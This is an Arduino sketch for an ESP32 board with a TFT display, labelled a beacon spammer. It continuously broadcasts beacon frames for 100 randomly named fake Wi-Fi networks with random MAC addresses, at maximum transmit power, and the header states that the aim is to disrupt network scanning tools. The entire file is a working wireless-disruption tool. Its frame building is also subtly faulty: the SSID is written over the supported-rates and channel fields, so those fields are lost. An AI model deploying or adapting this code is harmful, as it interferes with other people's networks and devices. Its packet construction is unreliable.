/*
================================================================================
ESP32 Beacon Spammer
Creates a flood of fake Wi-Fi networks to disrupt network scanning tools.
Created by Jules.
================================================================================
*/

#include <WiFi.h>
#include "esp_wifi.h"
#include <Adafruit_GFX.h>
#include <Adafruit_ST7789.h>
#include <SPI.h>

// ================================================================================
// CONFIGURAZIONE DISPLAY
// ================================================================================
#define TFT_CS    15
#define TFT_DC    2
#define TFT_RST   4
Adafruit_ST7789 tft = Adafruit_ST7789(TFT_CS, TFT_DC, TFT_RST);

// ================================================================================
// CONFIGURAZIONE ATTACCO
// ================================================================================
#define NUM_NETWORKS 100
#define SSID_LEN 16
#define CHANGE_INTERVAL 10000 // 10 secondi in millisecondi

char network_ssids[NUM_NETWORKS][SSID_LEN + 1];
uint8_t network_macs[NUM_NETWORKS][6];
unsigned long last_change_time = 0;


// ================================================================================
// STRUTTURA PACCHETTO BEACON
// ================================================================================
uint8_t beacon_packet[] = {
    0x80, 0x00, 0x00, 0x00,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff, // Destination MAC (Broadcast)
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // Source MAC (Randomized)
    0x01, 0x02, 0x03, 0x04, 0x05, 0x06, // BSSID (Randomized)
    0x00, 0x00,
    0x00, 0x01, 0x02, 0x03, 0x04, 0x05, 0x06, 0x07, // Timestamp
    0x64, 0x00, // Beacon Interval
    0x31, 0x04, // Capability Info
    0x00, 0x00, // Tag: SSID parameter set, length will be set later
    // SSID will be appended here
    0x01, 0x08, 0x82, 0x84, 0x8b, 0x96, 0x24, 0x30, 0x48, 0x6c, // Supported rates
    0x03, 0x01, 0x01 // DSSS Parameter Set: current channel 1
};

// ================================================================================
// FUNZIONI HELPER
// ================================================================================
void generate_random_mac(uint8_t *mac) {
    for(int i = 0; i < 6; i++) {
        mac[i] = random(256);
    }
}

void generate_random_ssid(char *ssid, int len) {
    const char charset[] = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789";
    for (int i = 0; i < len; i++) {
        int key = random(sizeof(charset) - 1);
        ssid[i] = charset[key];
    }
    ssid[len] = '\0';
}

void generate_network_list() {
    Serial.println("Generating new network list...");
    for (int i = 0; i < NUM_NETWORKS; i++) {
        generate_random_ssid(network_ssids[i], SSID_LEN);
        generate_random_mac(network_macs[i]);
    }
}

// ================================================================================
// FUNZIONI DI VISUALIZZAZIONE
// ================================================================================
void displaySpamming() {
  tft.fillScreen(ST77XX_BLACK);
  tft.setTextSize(3);
  tft.setTextColor(ST77XX_MAGENTA);
  tft.setCursor(20, 100);
  tft.println("Spamming 100");
  tft.setCursor(20, 140);
  tft.println("reti...");
}

// ================================================================================
// SETUP E LOOP
// ================================================================================
void setup() {
    Serial.begin(115200);

    // Inizializza il display
    tft.init(170, 320);
    tft.setRotation(2);
    displaySpamming();

    // Inizializza il Wi-Fi in modalità STA (necessario per inviare pacchetti)
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();

    // Inizializzazione base di esp_wifi
    wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
    esp_wifi_init(&cfg);
    esp_wifi_set_storage(WIFI_STORAGE_RAM);
    esp_wifi_set_mode(WIFI_MODE_STA);
    esp_wifi_start();

    // Aumenta la potenza di trasmissione al massimo (circa +20dBm)
    esp_wifi_set_max_tx_power(84);

    // Imposta il canale Wi-Fi (canale 1 in questo caso)
    esp_wifi_set_channel(1, WIFI_SECOND_CHAN_NONE);

    generate_network_list();
    last_change_time = millis();
    Serial.println("Beacon Spammer avviato...");
}

void loop() {
    // Controlla se è ora di cambiare la lista di reti
    if (millis() - last_change_time > CHANGE_INTERVAL) {
        generate_network_list();
        last_change_time = millis();
    }

    // Itera sulla lista di reti e invia un beacon per ciascuna
    for (int i = 0; i < NUM_NETWORKS; i++) {
        uint8_t packet[128];
        memcpy(packet, beacon_packet, sizeof(beacon_packet));

        // Imposta il MAC address dalla nostra lista
        memcpy(&packet[10], network_macs[i], 6);
        memcpy(&packet[16], network_macs[i], 6);

        // Imposta l'SSID dalla nostra lista
        int ssid_len = strlen(network_ssids[i]);
        packet[37] = ssid_len;
        memcpy(&packet[38], network_ssids[i], ssid_len);

        int packet_size = sizeof(beacon_packet) + ssid_len;

        // Invia il pacchetto
        esp_wifi_80211_tx(WIFI_IF_STA, packet, packet_size, false);
        delay(1); // Un piccolo ritardo tra ogni pacchetto
    }
}
